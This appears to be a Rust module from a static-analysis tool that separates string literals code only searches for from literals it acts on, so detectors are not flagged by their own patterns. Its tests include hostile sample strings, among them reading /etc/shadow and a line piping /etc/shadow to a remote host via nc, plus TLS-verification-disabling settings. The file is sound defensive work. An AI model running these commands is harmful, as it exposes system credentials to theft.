// Copyright (c) 2026 FDAI contributors
// SPDX-License-Identifier: BUSL-1.1

//! Tells text that the code acts on from text that it only looks for.
//!
//! A detector, a deny list or a parser holds the same strings as an attack: `cmd.contains("/etc/shadow")`
//! reads nothing. Here the literals that are compared or searched for are blanked, so that a rule which
//! looks for a dangerous string sees only the strings that the code passes on.

use analyzer_edb::Language;

/// Shorter literals (`"null"`, `"sh"`) are the values that comparison rules themselves look for.
const MIN_LITERAL: usize = 5;

const SEARCH_CALLS: &[&str] = &[
    "contains(", "includes(", "starts_with(", "startsWith(", "startswith(", "hasPrefix(", "HasPrefix(",
    "ends_with(", "endsWith(", "endswith(", "HasSuffix(", "indexOf(", "index_of(", "strip_prefix(",
    "strip_suffix(", "eq_ignore_ascii_case(", "equalsIgnoreCase(", "str_contains(", "Contains(",
];

/// End of the literal that opens at `at` and the range of its text.
fn literal(b: &[u8], at: usize, language: Language) -> Option<(usize, usize, usize)> {
    let quote = b[at];
    let raw_hashes = b[..at].iter().rev().take_while(|c| **c == b'#').count();
    let raw = language == Language::Rust && quote == b'"' && at > raw_hashes && b[at - raw_hashes - 1] == b'r';
    match quote {
        b'"' | b'`' => {}
        b'\'' if language != Language::Rust => {}
        _ => return None,
    }
    let mut i = at + 1;
    while i < b.len() {
        if b[i] == b'\\' && !raw {
            i += 2;
        } else if b[i] == quote
            && (!raw || b.get(i + 1..i + 1 + raw_hashes).is_some_and(|h| h.iter().all(|c| *c == b'#')))
            // The Rust frontend prints `"a=\"0\""` without the escapes.
            && (language != Language::Rust || raw || !b.get(i + 1).is_some_and(|c| c.is_ascii_alphanumeric() || *c == b'"'))
        {
            return Some((at + 1, i, i + 1 + if raw { raw_hashes } else { 0 }));
        } else {
            i += 1;
        }
    }
    None
}

fn is_only_matched(before: &str, after: &str, language: Language) -> bool {
    let mut before = before.trim_end_matches('#');
    if language == Language::Rust || language == Language::Python {
        before = before.strip_suffix(['r', 'b']).unwrap_or(before);
    }
    let before = before.trim_end().trim_end_matches('&').trim_end();
    let after = after.trim_start();
    let compared = |s: &str| s.ends_with("==") || s.ends_with("!=");
    if compared(before) || after.starts_with("==") || after.starts_with("!=") {
        return true;
    }
    if SEARCH_CALLS.iter().any(|c| before.ends_with(c)) || after.starts_with("in ") {
        return true;
    }
    // `matches!(x, "a" | "b")`, `"a" | "b" => ..`; the frontend writes `|` between patterns as `?`.
    let joins = |s: Option<char>| matches!(s, Some('|' | '?'));
    language == Language::Rust
        && (joins(before.chars().next_back())
            || joins(after.chars().next())
            || after.starts_with("=>")
            || (after.starts_with(')') && before.rsplit_once("matches!(").is_some_and(|(_, r)| !r.contains(')'))))
}

/// `code` with the text of every literal blanked that is only compared or searched for. None when
/// there is no such literal.
#[must_use]
pub fn without_matched_literals(code: &str, language: Language) -> Option<String> {
    let b = code.as_bytes();
    let mut out: Option<String> = None;
    let mut done = 0_usize;
    let mut i = 0_usize;
    while i < b.len() {
        let Some((from, to, end)) = literal(b, i, language) else {
            i += 1;
            continue;
        };
        if to - from >= MIN_LITERAL && is_only_matched(&code[..i], &code[end..], language) {
            let out = out.get_or_insert_with(String::new);
            out.push_str(&code[done..from]);
            done = to;
        }
        i = end;
    }
    out.map(|mut s| {
        s.push_str(&code[done..]);
        s
    })
}

/// Whether `code` is one string literal and nothing else. What is done with it stands in the call or
/// assignment around it, which is a node of its own.
#[must_use]
pub fn is_only_literal(code: &str, language: Language) -> bool {
    let code = code.trim();
    let b = code.as_bytes();
    let at = if language == Language::Rust { b.iter().take_while(|c| matches!(c, b'r' | b'b' | b'#')).count() } else { 0 };
    at < b.len() && literal(b, at, language).is_some_and(|(_, _, end)| end >= b.len())
}

/// Whether one of `needles` (lower case) stands in `code` other than as text that is searched for.
#[must_use]
pub fn acts_on(code: &str, language: Language, needles: &[&str]) -> bool {
    let kept = without_matched_literals(code, language);
    let low = kept.as_deref().unwrap_or(code).to_ascii_lowercase();
    needles.iter().any(|n| low.contains(n))
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn text_that_is_looked_for_is_not_acted_on() {
        for (code, language) in [
            (r#"low.contains("/etc/shadow") || low.contains("jndi:")"#, Language::Rust),
            (r##"host == "/etc/shadow""##, Language::Rust),
            (r##"hay.contains(r#"cat "/etc/shadow""#)"##, Language::Rust),
            (r#"matches!(p, "/etc/shadow" | "/etc/passwd")"#, Language::Rust),
            (r#"matches!(p, "/etc/shadow")"#, Language::Rust),
            (r#""/etc/passwd" ? "/etc/shadow""#, Language::Rust),
            ("cmd.includes('/etc/shadow')", Language::TypeScript),
            ("if '/etc/shadow' in cmd:", Language::Python),
        ] {
            assert!(!acts_on(code, language, &["/etc/shadow"]), "{code}");
        }
    }

    #[test]
    fn a_literal_alone_is_told_from_code_that_uses_it() {
        assert!(is_only_literal(r#""danger_accept_invalid_certs(true)""#, Language::Rust));
        assert!(is_only_literal(r##"r#"a "b" c"#"##, Language::Rust));
        assert!(is_only_literal("'NODE_TLS_REJECT_UNAUTHORIZED=0'", Language::TypeScript));
        assert!(!is_only_literal(r#"run("danger_accept_invalid_certs(true)")"#, Language::Rust));
        assert!(!is_only_literal(r#""a" + run("b")"#, Language::Rust));
    }

    #[test]
    fn text_that_is_passed_on_is_acted_on() {
        for (code, language) in [
            (r#"fs::read_to_string("/etc/shadow")"#, Language::Rust),
            (r#"if a.contains("shadow") { run("cat /etc/shadow") }"#, Language::Rust),
            (r#"Command::new("cat").arg("/etc/shadow")"#, Language::Rust),
            ("exec('cat /etc/shadow')", Language::TypeScript),
            ("open('/etc/shadow').read()", Language::Python),
            ("cat /etc/shadow | nc 10.0.0.1 9", Language::IaCWorkflow),
        ] {
            assert!(acts_on(code, language, &["/etc/shadow"]), "{code}");
        }
    }
}
